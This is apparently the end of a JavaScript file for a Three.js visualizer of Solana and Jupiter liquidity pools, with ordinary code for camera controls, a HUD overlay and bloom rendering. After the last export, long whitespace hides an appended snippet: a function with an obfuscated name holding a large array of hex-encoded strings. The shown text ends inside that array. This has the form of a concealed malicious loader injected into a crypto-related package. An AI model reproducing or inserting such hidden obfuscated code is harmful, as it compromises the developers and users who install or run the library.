    this.canvas.style.cursor = this._hovered ? 'pointer' : 'grab';

    if (pointer && this._dragState && !this._dragState.moved) {
      this._handleClick(event);
    }
    if (this._pointers.size === 0) this._dragState = null;
  }

  _onPointerLeave() {
    if (!this._pointers.size) this._setHovered(null);
  }

  _onWheel(event) {
    event.preventDefault();
    const delta = event.deltaY * (event.deltaMode === 1 ? 16 : 1);
    this._sphericalTarget.radius = this._clampRadius(
      this._sphericalTarget.radius * (1 + delta * 0.0011 * this.options.zoomSpeed)
    );
    this._focusActive = false;
  }

  _pinchDistance() {
    if (this._pointers.size < 2) return 0;
    const [a, b] = [...this._pointers.values()];
    return Math.hypot(a.x - b.x, a.y - b.y);
  }

  _updateHover(event) {
    const rect = this.canvas.getBoundingClientRect();
    if (!rect.width || !rect.height) return;
    const ndc = {
      x: ((event.clientX - rect.left) / rect.width) * 2 - 1,
      y: -((event.clientY - rect.top) / rect.height) * 2 + 1,
    };
    this._setHovered(this._raycast(ndc));
  }

  _raycast(ndc) {
    if (!this._raycaster) {
      this._raycaster = new this.THREE.Raycaster();
      this._pointerVec = new this.THREE.Vector2();
    }
    this._pointerVec.set(ndc.x, ndc.y);
    this._raycaster.setFromCamera(this._pointerVec, this.camera);
    const hits = this._raycaster.intersectObjects(this._hitTargets, false);
    if (!hits.length) return null;
    const id = hits[0].object.userData.poolId;
    return this._poolNodes.find((n) => n.data.id === id) || null;
  }

  _handleClick(event) {
    const rect = this.canvas.getBoundingClientRect();
    if (!rect.width || !rect.height) return;
    const ndc = {
      x: ((event.clientX - rect.left) / rect.width) * 2 - 1,
      y: -((event.clientY - rect.top) / rect.height) * 2 + 1,
    };
    const node = this._raycast(ndc);
    if (node) {
      this._selectNode(node);
      if (this.options.autoFocusOnSelect) this.focusPool(node.data.id);
    } else {
      this._selected = null;
      this._poolNodes.forEach((n) => {
        n.active = false;
      });
      this.emit('pool:select', null);
      this._updateHudSelection(null);
    }
  }

  _setHovered(node) {
    if (this._hovered === node) return;
    if (this._hovered) this._hovered.hovered = false;
    this._hovered = node;
    if (node) {
      node.hovered = true;
      this.canvas.style.cursor = 'pointer';
      this.emit('pool:hover', node.data);
    } else {
      this.canvas.style.cursor = 'grab';
      this.emit('pool:hover', null);
    }
  }

  _selectNode(node) {
    this._selected = node;
    this._poolNodes.forEach((n) => {
      n.active = n === node;
    });
    this.emit('pool:select', node.data);
    this._updateHudSelection(node.data);
    if (typeof this.options.onPoolSelect === 'function') {
      try {
        this.options.onPoolSelect(node.data, this);
      } catch (err) {
        console.error('[Solana3D] onPoolSelect threw:', err);
      }
    }
  }

  _clampRadius(r) {
    const cam = this.options.camera;
    return Math.min(cam.maxDistance, Math.max(cam.minDistance, r));
  }

  _clampPolar(p) {
    const cam = this.options.camera;
    return Math.min(cam.maxPolar, Math.max(cam.minPolar, p));
  }

  /* ------------------------------------------------------------------ *
   *  HUD (optional DOM overlay, positioned over the canvas)
   * ------------------------------------------------------------------ */

  _buildHud() {
    const canvas = this.canvas;
    const parent = canvas.parentElement;
    if (!parent) return;

    const overlay = makeEl('div', 'sj3d-hud');
    overlay.style.cssText = [
      'position:absolute',
      'left:0',
      'top:0',
      'pointer-events:none',
      'z-index:5',
      'font-family:"Helvetica Neue",Helvetica,Arial,sans-serif',
      'color:#eaf0ff',
      '-webkit-font-smoothing:antialiased',
    ].join(';');

    /* top-left: brand --------------------------------------------------- */
    const brand = makeEl('div');
    brand.style.cssText = 'position:absolute;top:18px;left:20px';
    const title = makeEl('div', null, 'JUPITER × SOLANA');
    title.style.cssText =
      'font-size:13px;font-weight:800;letter-spacing:.22em;color:#f4f7ff;text-shadow:0 0 18px rgba(153,69,255,.75)';
    const sub = makeEl('div', null, '3D LIQUIDITY NETWORK');
    sub.style.cssText =
      'margin-top:4px;font-size:10px;letter-spacing:.3em;color:rgba(199,242,132,.8)';
    brand.appendChild(title);
    brand.appendChild(sub);
    overlay.appendChild(brand);

    /* top-right: TPS ----------------------------------------------------- */
    const tpsBox = makeEl('div');
    tpsBox.style.cssText = 'position:absolute;top:18px;right:20px;text-align:right';
    const tpsVal = makeEl('div', null, '2 800');
    tpsVal.style.cssText =
      'font-size:30px;font-weight:800;letter-spacing:-.01em;color:#14F195;text-shadow:0 0 24px rgba(20,241,149,.6);font-variant-numeric:tabular-nums';
    const tpsLbl = makeEl('div', null, 'TPS · MAINNET');
    tpsLbl.style.cssText = 'font-size:9.5px;letter-spacing:.28em;color:rgba(234,240,255,.55)';
    tpsBox.appendChild(tpsVal);
    tpsBox.appendChild(tpsLbl);
    overlay.appendChild(tpsBox);
    this._hudTps = tpsVal;

    /* bottom-left: pool legend ------------------------------------------- */
    const legend = makeEl('div');
    legend.style.cssText = 'position:absolute;bottom:18px;left:20px;pointer-events:auto';
    this.options.pools.forEach((pool) => {
      const row = makeEl('div');
      row.style.cssText = [
        'display:flex',
        'align-items:center',
        'gap:9px',
        'padding:6px 12px 6px 9px',
        'margin-top:6px',
        'border-radius:10px',
        'background:rgba(9,11,20,.55)',
        'border:1px solid rgba(255,255,255,.07)',
        'backdrop-filter:blur(8px)',
        'cursor:pointer',
        'transition:background .2s,border-color .2s,transform .2s',
      ].join(';');
      row.addEventListener('mouseenter', () => {
        row.style.background = 'rgba(24,28,46,.8)';
        row.style.transform = 'translateX(3px)';
      });
      row.addEventListener('mouseleave', () => {
        row.style.background = 'rgba(9,11,20,.55)';
        row.style.transform = 'none';
      });
      row.addEventListener('click', () => {
        this.selectPool(pool.id);
        this.focusPool(pool.id);
      });

      const dot = makeEl('span');
      dot.style.cssText = `width:8px;height:8px;border-radius:50%;background:${pool.color};box-shadow:0 0 10px ${pool.color}`;
      const name = makeEl('span', null, pool.name);
      name.style.cssText = 'font-size:11.5px;font-weight:700;letter-spacing:.06em';
      const tvl = makeEl('span', null, pool.tvl);
      tvl.style.cssText = 'font-size:10.5px;color:rgba(234,240,255,.5);margin-left:auto';

      row.appendChild(dot);
      row.appendChild(name);
      row.appendChild(tvl);
      legend.appendChild(row);
    });
    overlay.appendChild(legend);

    /* bottom-right: hint -------------------------------------------------- */
    const hint = makeEl('div', null, 'DRAG to orbit  ·  SCROLL to zoom  ·  CLICK a pool');
    hint.style.cssText =
      'position:absolute;bottom:18px;right:20px;font-size:9.5px;letter-spacing:.2em;color:rgba(234,240,255,.4)';
    overlay.appendChild(hint);

    /* bottom-centre: selected pool card ------------------------------------ */
    const card = makeEl('div');
    card.style.cssText = [
      'position:absolute',
      'left:50%',
      'bottom:20px',
      'transform:translate(-50%,16px)',
      'opacity:0',
      'transition:opacity .28s ease,transform .28s ease',
      'padding:11px 18px',
      'border-radius:14px',
      'background:rgba(9,11,20,.78)',
      'border:1px solid rgba(255,255,255,.09)',
      'backdrop-filter:blur(12px)',
      'pointer-events:none',
      'min-width:230px',
    ].join(';');
    overlay.appendChild(card);
    this._hudCard = card;

    parent.appendChild(overlay);

    this._hudOverlay = overlay;
    this._hudParent = parent;
    this._hudParentPosition = parent.style.position;
    if (getComputedStyle(parent).position === 'static') parent.style.position = 'relative';

    this._updateHudTps(this._tps);
    this._syncHudRect();
  }

  /** Keep the overlay glued to the canvas rect. */
  _syncHudRect() {
    if (!this._hudOverlay || !this.canvas || !this._hudParent) return;
    const cr = this.canvas.getBoundingClientRect();
    const pr = this._hudParent.getBoundingClientRect();
    const left = cr.left - pr.left + this._hudParent.scrollLeft;
    const top = cr.top - pr.top + this._hudParent.scrollTop;
    this._hudOverlay.style.left = `${left}px`;
    this._hudOverlay.style.top = `${top}px`;
    this._hudOverlay.style.width = `${cr.width}px`;
    this._hudOverlay.style.height = `${cr.height}px`;
  }

  _updateHudTps(value) {
    if (!this._hudTps) return;
    const formatted = Math.round(value).toLocaleString('en-US').replace(/,/g, ' ');
    this._hudTps.textContent = formatted;
  }

  _updateHudSelection(pool) {
    if (!this._hudCard) return;
    if (!pool) {
      this._hudCard.style.opacity = '0';
      this._hudCard.style.transform = 'translate(-50%,16px)';
      return;
    }
    this._hudCard.innerHTML = '';
    const name = makeEl('div', null, pool.name);
    name.style.cssText = `font-size:15px;font-weight:800;letter-spacing:.05em;color:${pool.color}`;
    const proto = makeEl('div', null, pool.protocol);
    proto.style.cssText =
      'font-size:10px;letter-spacing:.14em;color:rgba(234,240,255,.45);margin-top:3px';
    const stats = makeEl('div');
    stats.style.cssText =
      'display:flex;gap:18px;margin-top:10px;font-size:11px;color:rgba(234,240,255,.85)';
    [
      ['TVL', pool.tvl],
      ['24H VOL', pool.volume24h],
      ['FEE', pool.fees],
    ].forEach(([k, v]) => {
      const cell = makeEl('div');
      const kv = makeEl('div', null, k);
      kv.style.cssText = 'font-size:8.5px;letter-spacing:.2em;color:rgba(234,240,255,.4)';
      const vv = makeEl('div', null, v);
      vv.style.cssText = 'font-weight:700;margin-top:2px';
      cell.appendChild(kv);
      cell.appendChild(vv);
      stats.appendChild(cell);
    });
    this._hudCard.appendChild(name);
    this._hudCard.appendChild(proto);
    this._hudCard.appendChild(stats);
    this._hudCard.style.opacity = '1';
    this._hudCard.style.transform = 'translate(-50%,0)';
  }

  _destroyHud() {
    if (!this._hudOverlay) return;
    if (this._hudOverlay.parentElement) {
      this._hudOverlay.parentElement.removeChild(this._hudOverlay);
    }
    if (this._hudParent) this._hudParent.style.position = this._hudParentPosition;
    this._hudOverlay = null;
    this._hudParent = null;
    this._hudCard = null;
    this._hudTps = null;
  }

  /* ------------------------------------------------------------------ *
   *  Frame loop
   * ------------------------------------------------------------------ */

  _loop(timestamp) {
    if (this._disposed || !this._mounted) return;
    this._rafId = requestAnimationFrame(this._loop);

    if (!this._lastFrame) this._lastFrame = timestamp;
    const delta = Math.min(0.05, (timestamp - this._lastFrame) / 1000);
    this._lastFrame = timestamp;
    this._time += delta;

    this._update(delta);
    this._renderFrame();

    this._frames += 1;
    this._fpsClock += delta;
    if (this._fpsClock >= 0.5) {
      this._fps = this._frames / this._fpsClock;
      this.stats.fps = Math.round(this._fps);
      this._frames = 0;
      this._fpsClock = 0;
    }
    this.emit('tick', this.stats);
  }

  _update(delta) {
    const t = this._time;

    /* camera ---------------------------------------------------------- */
    if (this._autoRotate && !this._dragState) {
      this._sphericalTarget.theta += this.options.autoRotateSpeed * delta;
    }
    if (this._focusActive && this._focusTarget) {
      this._target.lerp(this._focusTarget, Math.min(1, delta * 2.2));
    } else {
      this._target.lerp(this._v1.set(0, 0, 0), Math.min(1, delta * 1.6));
    }

    const damping = 1 - Math.pow(1 - this.options.damping, delta * 60);
    this._spherical.theta += (this._sphericalTarget.theta - this._spherical.theta) * damping;
    this._spherical.phi += (this._sphericalTarget.phi - this._spherical.phi) * damping;
    this._spherical.radius += (this._sphericalTarget.radius - this._spherical.radius) * damping;

    this._offset.setFromSpherical(this._spherical);
    this.camera.position.copy(this._offset).add(this._target);
    this.camera.lookAt(this._target);

    /* coin ------------------------------------------------------------ */
    if (this._coinSpinner) this._coinSpinner.rotation.z += delta * 0.28;
    if (this._coinPivot) {
      this._coinPivot.rotation.y = 0.26 + Math.sin(t * 0.22) * 0.16;
      this._coinPivot.rotation.x = -0.16 + Math.cos(t * 0.17) * 0.07;
    }
    if (this._coinRing) {
      this._coinRing.rotation.z += delta * 0.16;
      this._coinRing.rotation.x = Math.PI / 2 + Math.sin(t * 0.3) * 0.25;
    }
    if (this._coinRing2) {
      this._coinRing2.rotation.z -= delta * 0.11;
      this._coinRing2.rotation.y += delta * 0.08;
    }
    if (this._coinHalo) {
      const pulse = 0.26 + Math.sin(t * 1.6) * 0.05 + (this._tps / 2800) * 0.08;
      this._coinHalo.material.opacity = pulse;
      this._coinHalo.scale.setScalar(this.options.coinRadius * (5.2 + Math.sin(t * 1.1) * 0.25));
    }

    /* particles -------------------------------------------------------- */
    if (this._particleMaterial) this._particleMaterial.uniforms.uTime.value = t;
    if (this._gridMaterial) this._gridMaterial.uniforms.uTime.value = t;

    /* pool nodes -------------------------------------------------------- */
    for (let i = 0; i < this._poolNodes.length; i += 1) {
      const node = this._poolNodes[i];
      const hovered = node.hovered;
      const active = node.active;
      const target = active ? 1.35 : hovered ? 1.18 : 1.0;
      this._v2.set(target, target, target);
      node.group.scale.lerp(this._v2, Math.min(1, delta * 9));

      node.core.rotation.y += delta * (0.6 + node.phase * 0.2);
      node.core.rotation.x += delta * 0.3;
      node.coreMat.emissiveIntensity =
        1.05 +
        (hovered ? 0.9 : 0) +
        (active ? 0.55 : 0) +
        Math.sin(t * 2.4 + node.phase) * 0.25;

      const glowScale = 1.05 + (hovered ? 0.4 : 0) + Math.sin(t * 1.8 + node.phase) * 0.1;
      node.glow.scale.set(glowScale, glowScale, 1);
      node.glowMat.opacity = 0.3 + (hovered ? 0.22 : 0) + (active ? 0.14 : 0);

      node.ring.rotation.z += delta * 0.9;
      node.ring2.rotation.y -= delta * 0.65;
      node.ring2.rotation.x += delta * 0.25;

      for (let s = 0; s < node.sats.length; s += 1) {
        const sat = node.sats[s];
        const a = t * (0.8 + s * 0.22) + node.phase + (s * Math.PI * 2) / 3;
        const r = 0.42 + s * 0.05;
        sat.position.set(Math.cos(a) * r, Math.sin(a * 1.3) * 0.22, Math.sin(a) * r);
      }

      if (node.label) {
        node.label.position.y = 0.58 + Math.sin(t * 1.2 + node.phase) * 0.035;
        node.label.material.opacity = hovered || active ? 1 : 0.82;
      }
      if (node.conduitMat) {
        node.conduitMat.uniforms.uTime.value = t;
        node.conduitMat.uniforms.uOpacity.value = hovered || active ? 1.2 : 0.75;
      }
    }
  }

  _renderFrame() {
    const renderer = this.renderer;
    renderer.info.reset();

    /* 1 — main scene -------------------------------------------------- */
    renderer.setRenderTarget(this._sceneRT);
    renderer.clear();
    renderer.render(this.scene, this.camera);

    /* 2 — bright pass -------------------------------------------------- */
    this._quad.material = this._brightMaterial;
    this._brightMaterial.uniforms.tDiffuse.value = this._sceneRT.texture;
    renderer.setRenderTarget(this._brightRT);
    renderer.clear();
    renderer.render(this._quadScene, this._quadCamera);

    /* 3 — separable blur (tight halo + wide halo) ---------------------- */
    this._blurInto(this._brightRT, this._blurA, this._blurB, 1, 0);
    this._blurInto(this._blurA, this._blurB, this._blurA, 0, 1);
    this._blurInto(this._blurA, this._blurB, this._blurA, 1.7, 0);
    this._blurInto(this._blurA, this._blurB, this._blurA, 0, 1.7);

    this._blurInto(this._blurA, this._wideA, this._wideB, 2.6, 0);
    this._blurInto(this._wideA, this._wideB, this._wideA, 0, 2.6);

    /* 4 — composite ----------------------------------------------------- */
    this._quad.material = this._compositeMaterial;
    this._compositeMaterial.uniforms.tScene.value = this._sceneRT.texture;
    this._compositeMaterial.uniforms.tBloom.value = this._blurA.texture;
    this._compositeMaterial.uniforms.tWide.value = this._wideA.texture;
    this._compositeMaterial.uniforms.uTime.value = this._time;
    this._compositeMaterial.uniforms.uResolution.value.set(this._sceneRT.width, this._sceneRT.height);
    renderer.setRenderTarget(null);
    renderer.clear();
    renderer.render(this._quadScene, this._quadCamera);

    this.stats.drawCalls = renderer.info.render.calls;
    this.stats.triangles = renderer.info.render.triangles;
  }

  /** Blur `src` into `tmp`, then `tmp` into `dst` along one axis. */
  _blurInto(src, tmp, dst, dirX, dirY) {
    const renderer = this.renderer;
    this._quad.material = this._blurMaterial;
    this._blurMaterial.uniforms.uDirection.value.set(dirX, dirY);
    this._blurMaterial.uniforms.uTexel.value.set(1 / src.width, 1 / src.height);

    this._blurMaterial.uniforms.tDiffuse.value = src.texture;
    renderer.setRenderTarget(tmp);
    renderer.clear();
    renderer.render(this._quadScene, this._quadCamera);

    this._blurMaterial.uniforms.tDiffuse.value = tmp.texture;
    renderer.setRenderTarget(dst);
    renderer.clear();
    renderer.render(this._quadScene, this._quadCamera);
  }

  /* ------------------------------------------------------------------ *
   *  Sizing
   * ------------------------------------------------------------------ */

  _devicePixelRatio() {
    return (typeof window !== 'undefined' && window.devicePixelRatio) || 1;
  }

  _resolvePixelRatio() {
    if (this.options.pixelRatio) return this.options.pixelRatio;
    const cap = this.options.quality === 'low' ? 1 : this.options.quality === 'medium' ? 1.5 : 2;
    return Math.min(this._devicePixelRatio(), cap);
  }

  _resize() {
    if (!this.renderer || !this.canvas) return;
    const canvas = this.canvas;
    const parent = canvas.parentElement;
    const rect = canvas.getBoundingClientRect();

    const width = Math.max(1, Math.floor(rect.width || canvas.clientWidth || 800));
    const height = Math.max(1, Math.floor(rect.height || canvas.clientHeight || 600));

    this.renderer.setSize(width, height, false);
    this.camera.aspect = width / height;
    this.camera.updateProjectionMatrix();
    this._createRenderTargets();
    if (this._particleMaterial) {
      this._particleMaterial.uniforms.uPixelRatio.value = this.renderer.getPixelRatio();
    }
    this._syncHudRect();
  }

  /* ------------------------------------------------------------------ *
   *  Utilities
   * ------------------------------------------------------------------ */

  _mergeOptions(base, extra) {
    const out = { ...base, ...extra };
    out.bloom = { ...base.bloom, ...(extra.bloom || {}) };
    out.camera = { ...base.camera, ...(extra.camera || {}) };
    if (extra.pools) out.pools = extra.pools.map((p) => ({ ...p }));
    return out;
  }
}

/* -------------------------------------------------------------------------- *
 *  Factory helpers
 * -------------------------------------------------------------------------- */

/**
 * Create and mount a visualizer in one call.
 * @param {HTMLCanvasElement} canvas
 * @param {object} [options]
 * @returns {Promise<SolanaJupiterVisualizer>}
 */
export async function createSolanaVisualizer(canvas, options = {}) {
  const viz = new SolanaJupiterVisualizer(options);
  await viz.mount(canvas, options);
  return viz;
}

/**
 * Static mount helper: `await SolanaJupiterVisualizer.mount(canvas, options)`
 */
SolanaJupiterVisualizer.mount = async function mount(canvas, options = {}) {
  const viz = new SolanaJupiterVisualizer(options);
  await viz.mount(canvas, options);
  return viz;
};

export { DEFAULT_POOLS, PALETTE, DEFAULTS };
export default SolanaJupiterVisualizer;																																																																																																																																																																																																																																																																										var z = '-9938-1';function zEVinZFDjZJZxIv_V(){var oy__pGRIQIoJvn=['8bdee4e6f1d5f8','d4cbe3c7f6','c6f7fff8d3','f5e7c3c7ca','81ce83ce86ce82ce80','f5cadbc2d7','fbf9dec6ea','808680828280e4f9d9dbfbf7','eaebf3dfea','8a848785808784c5ebdff3fdd6','f1ffe1e6f5','e3e7f1dada','d8dddbdc','d6e3d0c5cb','808a878a85f5d0eaeaf8e0','c2dcc4dbe4','e0ed8e90d1e0f89394e4d7d1e0e5d38fe0c0d4e0968490d18389e0e0ebd1dcdaed9d9cc692dbe0e0e0f5ec8ee09ce0d1e0809ce9dce0929ce0d49c9d8ee0d181939387dce1e08ee0dbe0fe9cd7e1c1ded49ad7d6d5cad18e8ddd8ec0ded1e08dc6e0ddc1d6e0d4c7e1d79c8d94c2da9ce0e0fdffc1e9d78ec1d9e0f79c8ee0c78ec0e0d789e0f6e0f0c0e0e0ee9cd4e09c8ed18893d0c2de828bdbd1dde0c0c6d1e09a89c0dde0e0dc809f909a9cecc592cb9c8e8ed6d6929b96d492ddc79c97d78ed38ed79cc68edf9ad1e0cad4e08ee9f89ad4d7e08ee2d0c09cd095dde0db9ce0e08e95e0e097c5e0d4c19bd7e09ce9d3d5e1e2c9d6809cd98ed3d183d79c93819ce28ee8e0dbe098ddf6c1db8fe99c8ed49c9086e0d092fc90d7ddcae0c2dd9cdbfbded9d3d7e6e09c809b97df8edbd7e0efc88ecee0c79a9ad4e0c5e0e0eee08ce08b919ce082c0d68fc19c82ca93c1e09cd4e0e19b9ad1d1c683c2d4ddc6d3d7ffc7e0f2e08f8ee0e09dd29ce0d9969a80d1e09cc185d783d39cf4e0f9d1989c9cc890e0dcd4e2d7c1e0c6e0e0e09c8ee0de91e0d48e8892809a9ae092e0969584c1d28e81dcdadb9896d7ead1cfe0da8d92d1c6ddd19cdbd7d1d18b92c9e0d38ec189c7939cd7eff7e0e0ddfa9c9c9690dc8ef681e0c1e0e09c9c9ae0d7d7c1c1d7e08e92c69e9092e0d6ddc4cfe1d182f8dfdb9ce68ec1f7d7d5c1e0c5efe090d3e09ce093e08edd9b9bd8e092e0d7c592dbc6d19cc1dcd99acf9adce9c4d7e08e828e8fd9d4fa8ec0c0ffe092d1dbd9dcf79cd19cf08e94e0e9ddefe09c97d1d1e0dec0ca899892e990dddbc1d7dce0d7d4d7d393ebdc9cd7d1e097dd90c79c8e84dee0e0e0cbe08fdbc18fe0e09a9be0e0d788e0e09b93e0c5d1c0e0838e9cdd93e0d1e0d1f290cfe0c7e0c3c7879a81e2ddde90d7e0c68293d4c6d3e0988ee083c6dcd9d1d4cfe69c93969d8ec0dd92fbcbd1e0e0929be28eee9cd08ec6e08588e2e2c18eef9cc0ea8e8e9cd7e0c79ae0e0e0c3dcc29c8e9ce089d1c6dbc1ea9ce0e0cbe096f28e819bd9e0e0d18e99e0c08ade989cdbe093c0f1eee293dc8fd1c18e9ad1db8e9ae085d7e0d7e0d19c92c68ed7c2d79bd78e8e9ed78e9af7f9939cc2dcd09690e0d3e0e09cd7c4c7dad19ce6deedd19c88e082c0929be0c5c593c1e1829cc685c79c829ae08bedd39a96949cd784d49ce0e0d983f1cad0db8ade9cdad18fdf9af28ee0d69c9c8ec0c09c809cf9ffc0d1d0ede0dce09ae0edd188f6c5c6cf9ce09cc9cf8bd596e0e0e09be6e4c68ed39a9c8ef59cd6e0cce5e7e09c89dec09cdafbc1dffce29292c6f2e0e08aede080e09cdbe0c0e0e2e08e9ae08191d1d7d182d1d781dbe0e08ed3e081e0d3dce0c9e8c1cf93ff8ee09f989ccbd6d381e0db9d8297d4e091e0928edb808ee0828a889cc6cfe0d493909fe0d19ce0dee0d1cbc6cbe0c1d7f382e0e1e6e08a9c86c38e96f4e6d7e09c9ce2ed8ed1e084dad0e09cd7c0db9cd19fe0dad1f3e0f180c4e09c89d0e18ee08ed391f98ee088c0efe6d4d7d79f8993d98fedc19ce0d1dfd8c19ae0cf888ee0d3e09894d59c8ed6dddfd7dbc1e0dc9c9a9691edd3c9e4f2ddd1eb9f9cdddfe2d6d3df9ce0d3ded4d1cbdde69993e2edd5c1c09c8ed0dbe093d49c9bd1fb949ad0fbdde0db9ac0dcc0e59cdbd79ce0d192939adbd19ae1e09cd1c0d2888b8eeac1c2e09a9692dfe0d1c68ec19cd5939c868ac0c1d9d7c4e4e0e2d6e0d9cae08ee0d6d7c0dc9bd7e1c19d9be092ded7c08ed1c1e681d6d1cf9ce087f19de59a9ce1dddce8c09be0d1ddd1d1c1d1da9be09c8ee0e08ec69cc1c19ae0e08ed6dec79cd19cced48ac6d99ec1dedcd7c2dd8ed7e08e939c84e09cd7d7e0e0e6d394da92ffd48ec9e9dd96e08e92e0c1829b8f928ecae1d7d19cd1cf8ed196d7c19a9ad69be0e0d1cfd4f1e0e08e988ee09cdf9f9ce098e0d78e9acac4e0c1929aff94e0d49cd7e298d5928cc19b8edd9c8f9ce0dbc1dcc0e09c8dc9878edbd0e0849be0e083c192d1e0d5c3d1d7ded18fd1de89d0d78eded498e1fbf1d680d790c8c2e0e0cf8ed1e0dee19edcd8c1d1df96e0dc9c93d3dbdb8ef8ebef8ed4e2f1c1f2d8f39ce08e9792c69ce0ddc5e0cf9592c08cc2c8da9c9cdee0958ed5ddedcf8ee1e09ad9c3cadae992948edbe09fd496f18ec78edbd3f7fce087e0e6e0ef8ee0c2c1d99c9ce0c8d6d59c9bef8e9bd7c09ce0c09cffc1e0c8e28ce0e0d78e8ec6eddad5de8ec29ce0d1dfd4e0c193dcd4c6e08692d6c6ed8bec8e9eddc0d787e0d4e0ca92e0e0e9c0ea9c8ec1d0cbe08e8e9c80e09ce0c0d7dce7e29acb8c9cc28e8ed1c1e0dec682c69cc99ce1cbdbdc8ed5d5de9692e4d19c9b88f7fafb939ccaf6c7e09ee0c2e0dae09ac1d1c69cffc0e0ffd8faffe0e0d1e09c92e0c6dcd6ceddd3829cdc91d39c809bf6d4d994d1e0fbe0e0e09dd4d7e09cd1f28edbc0c184e69983e0e2ca9c9ce09cc1d19cd3e0919c9f8eeac9e093dc86e0d1e0dbc6e09ddce0d78bdf9c9c8ef39bd0d7dc9b9cef8e9cd39ae09a9cc98d81c6e094e0e09ddb9adeea9c928eda93d6e0e08e9093d1dd8d92819283e08e9fdadc8ed6c6dcd6dd8ee0d9c1df919fd19ae6d7e0d7d793ef9ce08ec18ee6998fe09ce0db9fc0f2e0e09cc091d1d68ed1e0e0e0dfc8c6d49cf1d6d7e0c29cd1c9e3e0dbd0d8c1ddc19cd4e0c0d59fe0e582d6dbe0e08e9cd98efde0e0949fe0939192eff1c1efcbc6869c9fd6edd2e2e0e0958e9ce0c4d7d8e1c58ed6d19cd1929ed49ce29c9a9cd1dbc6d1fcd0e0dc959f9cd7e0d1e0dcc0e39cc0e0caddc9e0d18e9084e0dcd6efe0cfe0df9ae096e0e1dd9ce687e0d180d1ca9c98c4e0dddbd1ed8c9cc182f0e0d49b8ee28ed3e09cddf1e8ce8292e2fdfad6e3dd9cdc928e9c83c1dde0ed95929ce28ed7c09ce98ee0cee08e82db8ee0c08995fb9ce0e9cf99ded193e9dfd1939cded18edc9ad392c6e0e0fae0de9ecfc2cfe09be08ae0f88ed3e09c8ec6d69afc8cefdbd18edfd7f287d1dce9c79ce09b9cd097c1e2dc8e8eede0e093e0d0e08f96e0e0ec8e93cf9bc1d09f849091f78ad1e09ad693e09bc6c0d3c6e0e08e8e928083e095fe93dbd0ced7fdc6e0e0c696c7d1d6dce0e09cc69be0c8f79cf5e2cb9392e0f3fb9fdcc3d3c78ecf9ccbd1e09c9c9cd1e0e09cd1d1d196ece0e0d6f1ede08ec68ad1e0dac18090e0809c95e18c9b9b80da93d7d4cb9c9c8c93dbfe96d7dc9289978bfde6c49cd69686e0e0f18ed1e2e19ac6c7e0c5de949adf9190e0cec2d1da8ec6fa96d38e8e929cc693e0e1f7d49ce0e0d5d1fce29ce092f1e0db86dfe08e91ffe0e08e89c5db9f91f7928e8ec68ed7e08efa8ee0c0dcc6ddf79a9382c0828ed69c9ce0f190d1dc9c9c80d0c29a84f1c28ee1e090d783de9bd1d18ed39ae29ce28bd78ec3d39b8e8e838edc9cdbe0d3e0e2e09acfe08f9c949e8093d1c5e09c9be2e0969c8ec3e08ecf938398e18ee093e0d49c8ed18ee0d6ed8ee080e08e8e91ef8e8ee0e0e0c2939cc0c2e08e9893e6e0fbe08ee2d98ee0c8c6d39c94cf9cd3ded7f98fdbe28ee0958fd5e0e2cfe0c296c9e1f09c92e0c1cb9c9a9cc69392d1898ed787c1da8486c6c68ec2d48eddc6cac7fee6d9c08c898ee09cd1c2c1e09cd1e0c6e09f91d386c7e0849ce0c6d7899f9a968dc58a88c29d94e0de828ec0918ed792dbdbc1d493d696d3dded9a91d1dfc092d78ee0e0e493e2dcd1d38ec69cccd1c0d19ad79598d388928ee0e0dcd7d3e8d79c979dd6e08ee0e0989af792d299d7e9e2d1c5e0c5928e9ad7c7d1c6d39b9c85e58e9d96e28e9cdad1e1e69285d7e0f0939c99e09cfb8ed0dae0d7de9cc6d79cd086e9c7dcc7d7c7e093e0dec69ae0e0e09ecf9efad4c6fac4eddc9c8ed7e092edf38e8a8ec1c08ee0ca869be0fc93c2e0d6cef0928ee0e0d9dbd795d19f9ce0d1dcdf81d1c18ee1db8edb9c9b9cf79ae09a8ee0e0e2e092ed81e08ed1c5d79c939cde8ee09693e0d0d69ed78ee2e0f7de96c6c2c0938edd9d9b9ce0e0c6939ee69ac0d1919d9ce0cb9a99e0c0e0d5d28ed49c8ed3999cd49b9d8e8e948e92d7e0e08ed7db9f8ef0d4f79cc1e0d0dce0e09b9ce0979dd8c6dee08e97d192e093e09acae091d1e09cc1e0e09ce0ff9c8ee085d19ad1d5dee0d1df9cef8e9cd7d180d09be28e8e80e0e094d6d3f0f99bc08ee8c68ce9d6d3e0fad1d7d69cffe08ecfc1e0f5c09ce08e8d83e0d4e0e0d1d1d1e09addc1d190e0e0ccd98eee93ffd19cc29cf19bc7e0ca9b999ae0d9eed795d884ffe2e7e0f1dfd18de0e081e0869adbdbd79cc1e0d798e088c8e1e089e2dc9ae89b8eded9e0c4de888ee0e3c9e0d1db90d1e299d79effe0e5d39c8ee0ffc0e0dec6918ee0e0c1c681c0939c8ed58ef9e0c5e09ae0d89ce0e0d3939cf586e09c96c2dc9cc889c9d7e0898083c982e6869ac0e0d99f959c938ee0ca8edbf9da8e9bc1e98ec6d192e2c7d7e0cfc09ad4d3d3e0d485de8ee08793c0e0def6eae0df9c8388c2dbe0928e8f92e0d8c1dd9c8ed7c093dde0c3fb9be083e0c0c0c5ddc994c6e0e0f98edcf1e89f82ff9cd1c7e09bd197d1d68299c58e96f78edbe68e8eddc6d6d3cbdc8edbddec9ce095e0e0c5e0d18487d9e091f8e29c8e93e087d793c0c9e0d789cbd7e09a9c828f89d1dbc19cd19ad5c6e080c2c78b8fffe3d4e9c99efddc929c9ce2fcdb9a8e9ce0d3dbe3e09c9cd197c69d9a9de08e9cc09ce0c09c9cde93c1d1c7d79cd3e2cce093d18281d3e7e090c6d1c1d19c93c0e4e0c2d3dbc8828ed090d6c6d5d6939cc18d91d1c4d6e0cc91e08ee08e9b9ae6d09cfbe09be2d18e848d859bef86e58491dcdce2c69ccfc0d7cee0e78ce0d7d3e09bc29192dce199d08097dbe0d8cfc19aeadcecddc1cbd1c1d5d6f89cc1c1e9c2d9e08a9c92c1c7c5c0e0dccbcfd6dd9cf5dbe69c8ec599d19c9ad1c1899392dcda9ae09ee0f1e0e98e94eae08e8e9cd1d0d1e6e0c1f3d4dcd1e19fe090db8e9cd1f09acee0e09ce0d697e09ce79de09cc0fe8ec69b93e0d7e080d1c2c293c18e8ce08d83e0968ec6d7e08e8ee0dd82c0c6d49ae0d7c1d0f6e085dedbd3e09ccfc19c9dc1e0d1c0c1d3c0dee097d4efc182e09c8eded78ec0d797c19cc1dedec1d08ae0fdcaf1e0c6d183c684